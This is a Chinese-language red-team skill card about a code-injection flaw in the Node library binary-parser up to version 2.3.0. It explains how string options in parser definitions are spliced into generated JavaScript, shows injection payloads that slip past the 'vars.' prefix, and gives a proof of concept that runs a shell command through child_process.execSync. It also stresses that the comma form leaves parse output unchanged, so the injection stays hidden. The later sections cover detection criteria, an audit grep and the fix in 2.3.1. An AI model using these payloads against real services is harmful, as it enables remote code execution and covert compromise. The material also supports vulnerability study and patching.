---
name: binary-parser-option-injection
aliases: ["node解析库版本太老能打吗", "选项字符串拼进代码执行", "js里拼选项能命令执行吗"]
description: "Use when Node 服务用 binary-parser <=2.3.0 且解析定义可控：选项字符串拼进 generateVariable 执行任意 JS。"
version: 1.0.0
revision_date: 2026-11-24
license: MIT
category: redteam
tags: [node, npm, binary-parser, code-injection, codegen, cve, abraxas, rce, 供应链, cve-2026-134814]
---

# binary-parser <= 2.3.0 — 定义选项注入 JS 代码（cve-2026-134814，abraxas lab）

CVSS 4.0 **9.2** `AV:N/AC:H/AT:P/PR:N/UI:N/VC:H/VI:H/VA:H`，CWE-94。**<= 2.3.0**，修在 **2.3.1**。前提：攻击者能控制传给 `binary-parser` 的 parser 定义（例如"用户可配置报文格式"的解析服务、规则引擎、协议网关）。

## 一、机制

`binary-parser` 在运行时由定义生成 JS 源码。字符串型选项被直接插进源码，路径：

```
ctx.generateOption(value) → ctx.generateVariable(name)
```

```js
generateVariable(name) {
    const scopes = [...this.scopes[this.scopes.length - 1]];
    if (name) scopes.push(name);
    return scopes.join(".");        // -> "vars." + <attacker string>
}
```

前缀 `vars.` 粘在攻击者字符串前面 —— 这就是全部的对抗条件。裸表达式会死：

```js
"1+1"                          -> vars.1+1              SyntaxError
"globalThis.X=1"               -> vars.globalThis.X=1   TypeError（vars.globalThis 不存在）
```

两种能活：

```js
// 链式赋值：适合语句位置
"x=globalThis.X=1"             -> vars.x=globalThis.X=1

// 逗号表达式：适合 + 之后/函数参数位置
"x,globalThis.X=1"             -> buffer.subarray(offset, offset + vars.x, globalThis.X=1)
```

逗号形态最阴：额外实参被 `TypedArray.subarray` 忽略，**解析结果完全正常**，注入对只看输出的监控不可见。

## 二、受影响选项（全部走同一个 generateOption）

`string.length`、`buffer.length`、`array.length`、`wrapped.length`、`seek.length`、`array.lengthInBytes`、`array.key`、`choice.tag`、`pointer.offset`、`namely()` 的 alias。

## 三、武器化（推断链，lab 只做到写全局标记；命令执行按现场 CJS/ESM 自测）

```js
const Parser = require('binary-parser').Parser;
const def = { type: 'string', length: 'x,globalThis.process.mainModule.require("child_process").execSync("id")', encoding: 'utf8' };
new Parser().string('s', def).parse(Buffer.from('AAAA'));
```

生成的代码形如 `vars.x,globalThis.process...`，在 Node CJS 里 `process` 是全局，`mainModule.require` 拿回 require → 命令执行。ESM/打包环境下退化为写全局、改原型、污染 `Object.prototype` 等（仍然是有影响的完整性破坏）。

lab 的 witness 只是置 `globalThis.__W132784__=1`，并且**校验 witness 而不是 parse 成功** —— 因为静默注入的 parse 恰恰是成功的。

## 四、判据

- **L1**：依赖版本 `npm ls binary-parser` ≤2.3.0。
- **L2**：定义来自外部（HTTP 参数、数据库、配置文件、模板），能塞自定义 `length/tag/offset`。
- **L3**：注入 `globalThis.__X__=1` 后进程内可读到，或 `process.mainModule.require` 链执行命令。

2.3.1 上注入直接抛 `Error: Invalid reference`（它把选项校验成标识符路径 `foo` / `$parent.len`）。

## 五、坑

- **数据不是注入面**：只有"定义"被插值，解析不受信任的二进制数据但定义可信时安全。
- 合法用法 `length: "len"` 和 `length: () => 2` 在两个版本都能跑；2.3.1 拒绝 `"len - 1"` 这类算术（**破坏性变更**，只在 parse 时炸，只 import 的测试套件发现不了）。
- 这是 **CVE-2026-1245 的不完整修复**：上一个补丁只校验字段名和 encoding，其他字符串选项照样拼。
- 前端打包（webpack/vite）里 `process` 可能被 shim，payload 要按环境改；先 L3 用 `globalThis` 写标记确认执行。

## 六、修

升 2.3.1+；不能升就把 parser 定义锁成服务端常量/白名单，禁止外部传 `length/tag/offset/key` 等选项。审计：`grep -rn "new Parser\|\.string(\|\.array(" src/ | grep -v node_modules`，再查这些定义是否来自请求。

## 七、相关卡

`api-param-name-discovery`（参数面）、`node-*` 类代码注入思路可复用到任何"模板字符串拼进 new Function"的库；`supply-chain` 面见 `dependency-confusion`。
